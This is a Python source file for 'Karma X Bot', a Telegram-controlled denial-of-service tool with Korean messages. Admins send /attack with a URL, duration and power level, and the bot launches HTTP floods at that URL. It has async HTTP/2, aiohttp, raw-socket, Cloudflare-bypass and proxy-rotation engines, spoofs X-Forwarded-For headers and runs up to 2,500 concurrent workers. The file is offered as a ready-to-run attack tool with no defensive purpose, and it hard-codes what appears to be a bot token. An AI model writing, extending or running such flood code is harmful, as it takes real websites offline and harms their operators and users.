# karma_x_bot.py
# pip install pyTelegramBotAPI httpx[http2] aiohttp cloudscraper pysocks

import os
import time
import random
import asyncio
import ssl
import socket
import threading
from datetime import datetime, timedelta
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor

import telebot
import httpx
import aiohttp
from aiohttp import ClientSession, TCPConnector
import cloudscraper

# ==================== CONFIG ====================
BOT_TOKEN = "MTU3NTg0MjkxNjE2Nzk4MzIzNw.GYjXnJ.YS15piYvBJuBGpg2E3GxUpkNUHr2Xvf-yFM62Q"
ADMIN_IDS = [1350789101179109408]

MAX_POWER = 30
MAX_DURATION = 1800
DEFAULT_POWER = 8

PROXY_FILE = "proxy.txt"
UA_FILE = "ua.txt"

# ==================== GLOBAL ====================
bot = telebot.TeleBot(BOT_TOKEN)
running = {}
ua_list = []
proxy_list = []

def load_resources():
    global ua_list, proxy_list
    if os.path.exists(UA_FILE):
        with open(UA_FILE, "r", encoding="utf-8", errors="ignore") as f:
            ua_list = [l.strip() for l in f if l.strip()]
    if not ua_list:
        ua_list = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
        ]
    if os.path.exists(PROXY_FILE):
        with open(PROXY_FILE, "r", encoding="utf-8", errors="ignore") as f:
            proxy_list = [l.strip() for l in f if ":" in l.strip()]

load_resources()

def is_admin(uid: int) -> bool:
    return uid in ADMIN_IDS

def rand_ua() -> str:
    return random.choice(ua_list)

def rand_path() -> str:
    junk = ''.join(random.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=random.randint(4, 11)))
    return random.choice(["/", f"/{junk}", f"/?v={random.randint(1000,99999)}", f"/index?{junk}", f"/{junk}.php"])

def spoof_ip() -> str:
    return f"{random.randint(11,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"

# ==================== ENGINES ====================
async def engine_async(url: str, duration: int, workers: int, stop_event: threading.Event):
    end = time.time() + duration
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    limits = httpx.Limits(max_connections=workers, max_keepalive_connections=workers)
    timeout = httpx.Timeout(6.0, connect=3.0)

    async with httpx.AsyncClient(http2=True, limits=limits, timeout=timeout, verify=False) as client:
        async def worker():
            while not stop_event.is_set() and time.time() < end:
                try:
                    headers = {
                        "User-Agent": rand_ua(),
                        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
                        "X-Forwarded-For": spoof_ip(),
                        "X-Real-IP": spoof_ip(),
                        "Client-IP": spoof_ip(),
                        "Connection": "keep-alive",
                    }
                    await client.get(base + rand_path(), headers=headers)
                except:
                    pass
        await asyncio.gather(*[worker() for _ in range(workers)], return_exceptions=True)

async def engine_aio(url: str, duration: int, workers: int, stop_event: threading.Event):
    end = time.time() + duration
    connector = TCPConnector(limit=workers, limit_per_host=workers, force_close=False)
    timeout = aiohttp.ClientTimeout(total=6)

    async with ClientSession(connector=connector, timeout=timeout) as session:
        async def worker():
            while not stop_event.is_set() and time.time() < end:
                try:
                    headers = {
                        "User-Agent": rand_ua(),
                        "X-Forwarded-For": spoof_ip(),
                        "Connection": "keep-alive",
                    }
                    async with session.get(url + rand_path(), headers=headers, ssl=False) as resp:
                        await resp.read()
                except:
                    pass
        await asyncio.gather(*[worker() for _ in range(workers)], return_exceptions=True)

def engine_socket(url: str, duration: int, threads: int, stop_event: threading.Event):
    parsed = urlparse(url)
    host = parsed.netloc.split(":")[0]
    port = int(parsed.netloc.split(":")[1]) if ":" in parsed.netloc else (443 if parsed.scheme == "https" else 80)
    end = time.time() + duration

    def worker():
        while not stop_event.is_set() and time.time() < end:
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
                sock.settimeout(4)
                sock.connect((host, port))
                if parsed.scheme == "https":
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    sock = ctx.wrap_socket(sock, server_hostname=host)

                for _ in range(150):
                    if stop_event.is_set() or time.time() >= end:
                        break
                    ip = spoof_ip()
                    req = (
                        f"GET {rand_path()} HTTP/1.1\r\n"
                        f"Host: {host}\r\n"
                        f"User-Agent: {rand_ua()}\r\n"
                        f"X-Forwarded-For: {ip}\r\n"
                        f"X-Real-IP: {ip}\r\n"
                        "Accept: */*\r\n"
                        "Connection: keep-alive\r\n\r\n"
                    )
                    sock.sendall(req.encode())
                sock.close()
            except:
                pass

    with ThreadPoolExecutor(max_workers=threads) as exe:
        futures = [exe.submit(worker) for _ in range(threads)]
        for f in futures:
            f.result()

def engine_cf(url: str, duration: int, threads: int, stop_event: threading.Event):
    end = time.time() + duration
    scraper = cloudscraper.create_scraper(browser={"browser": "chrome", "platform": "windows"})

    def worker():
        while not stop_event.is_set() and time.time() < end:
            try:
                scraper.get(url, timeout=6)
            except:
                pass

    with ThreadPoolExecutor(max_workers=threads) as exe:
        futures = [exe.submit(worker) for _ in range(threads)]
        for f in futures:
            f.result()

async def engine_proxy(url: str, duration: int, workers: int, stop_event: threading.Event):
    if not proxy_list:
        return
    end = time.time() + duration

    async def worker(proxy):
        proxy_url = f"http://{proxy}"
        async with httpx.AsyncClient(proxies=proxy_url, timeout=6.0, verify=False) as client:
            while not stop_event.is_set() and time.time() < end:
                try:
                    headers = {
                        "User-Agent": rand_ua(),
                        "X-Forwarded-For": spoof_ip(),
                        "Connection": "keep-alive",
                    }
                    await client.get(url + rand_path(), headers=headers)
                except:
                    pass

    tasks = [asyncio.create_task(worker(random.choice(proxy_list))) for _ in range(workers)]
    await asyncio.gather(*tasks, return_exceptions=True)

# ==================== CONTROL ====================
def start_attack(chat_id: int, method: str, url: str, power: int, duration: int):
    if chat_id in running:
        return False, "이미 공격 중. /stop 먼저."

    stop_event = threading.Event()
    until = datetime.now() + timedelta(seconds=duration)
    workers = min(2500, power * 130)

    def runner():
        try:
            if method == "async":
                asyncio.run(engine_async(url, duration, workers, stop_event))
            elif method == "aio":
                asyncio.run(engine_aio(url, duration, workers, stop_event))
            elif method == "socket":
                engine_socket(url, duration, max(80, workers // 2), stop_event)
            elif method == "cf":
                engine_cf(url, duration, max(60, workers // 3), stop_event)
            elif method == "proxy":
                if not proxy_list:
                    bot.send_message(chat_id, "proxy.txt 비어있음")
                    return
                asyncio.run(engine_proxy(url, duration, workers, stop_event))
            elif method == "full":
                def t1():
                    asyncio.run(engine_async(url, duration, workers // 2, stop_event))
                def t2():
                    engine_socket(url, duration, workers // 2, stop_event)
                th1 = threading.Thread(target=t1)
                th2 = threading.Thread(target=t2)
                th1.start()
                th2.start()
                th1.join()
                th2.join()
        finally:
            if chat_id in running:
                del running[chat_id]
                try:
                    bot.send_message(chat_id, f"✅ 종료\n`{method}` → `{url}`", parse_mode="Markdown")
                except:
                    pass

    running[chat_id] = {
        "stop": stop_event,
        "info": f"{method} | power {power} | {duration}s → {url}",
        "until": until,
    }
    threading.Thread(target=runner, daemon=True).start()
    return True, f"🚀 시작\n메서드: `{method}`\n파워: `{power}`\n동시성: `\~{workers}`\n시간: `{duration}`초\n타겟: `{url}`"

def stop_attack(chat_id: int):
    if chat_id not in running:
        return False, "진행 중인 공격 없음"
    running[chat_id]["stop"].set()
    info = running[chat_id]["info"]
    del running[chat_id]
    return True, f"🛑 중지됨\n{info}"

# ==================== COMMANDS ====================
@bot.message_handler(commands=["start", "help"])
def cmd_help(m):
    if not is_admin(m.from_user.id):
        return bot.reply_to(m, "권한 없음")
    text = (
        "*Karma X Bot*\n\n"
        "`/attack <method> <url> <seconds> [power]`\n"
        "`/stop`  `/status`  `/methods`\n\n"
        "예시:\n"
        "`/attack full https://example.com 120 10`\n"
        "`/attack async https://example.com 180 12`"
    )
    bot.reply_to(m, text, parse_mode="Markdown")

@bot.message_handler(commands=["methods"])
def cmd_methods(m):
    if not is_admin(m.from_user.id):
        return
    text = (
        "*메서드*\n"
        "`full` - async + socket (최강)\n"
        "`async` - HTTP/2\n"
        "`aio` - aiohttp\n"
        "`socket` - 로우 소켓\n"
        "`cf` - Cloudflare 우회\n"
        "`proxy` - 프록시\n\n"
        f"power: 1\~{MAX_POWER}"
    )
    bot.reply_to(m, text, parse_mode="Markdown")

@bot.message_handler(commands=["status"])
def cmd_status(m):
    if not is_admin(m.from_user.id):
        return
    if m.chat.id in running:
        info = running[m.chat.id]["info"]
        left = int((running[m.chat.id]["until"] - datetime.now()).total_seconds())
        bot.reply_to(m, f"🔥 진행 중\n{info}\n남은 시간: `{left}`초", parse_mode="Markdown")
    else:
        bot.reply_to(m, "현재 공격 없음")

@bot.message_handler(commands=["stop"])
def cmd_stop(m):
    if not is_admin(m.from_user.id):
        return
    ok, msg = stop_attack(m.chat.id)
    bot.reply_to(m, msg)

@bot.message_handler(commands=["attack"])
def cmd_attack(m):
    if not is_admin(m.from_user.id):
        return bot.reply_to(m, "권한 없음")

    parts = m.text.split()
    if len(parts) < 4:
        return bot.reply_to(m, "사용법: `/attack <method> <url> <seconds> [power]`", parse_mode="Markdown")

    method = parts[1].lower()
    url = parts[2]
    try:
        duration = int(parts[3])
        power = int(parts[4]) if len(parts) > 4 else DEFAULT_POWER
    except:
        return bot.reply_to(m, "시간이랑 파워는 숫자로")

    power = max(1, min(MAX_POWER, power))
    duration = max(10, min(MAX_DURATION, duration))

    if not url.startswith("http"):
        return bot.reply_to(m, "URL은 http/https로 시작")

    ok, msg = start_attack(m.chat.id, method, url, power, duration)
    bot.reply_to(m, msg, parse_mode="Markdown")

# ==================== START ====================
if __name__ == "__main__":
    print("[*] Karma X Bot started")
    print(f"[*] UA: {len(ua_list)} | Proxy: {len(proxy_list)}")
    bot.infinity_polling()
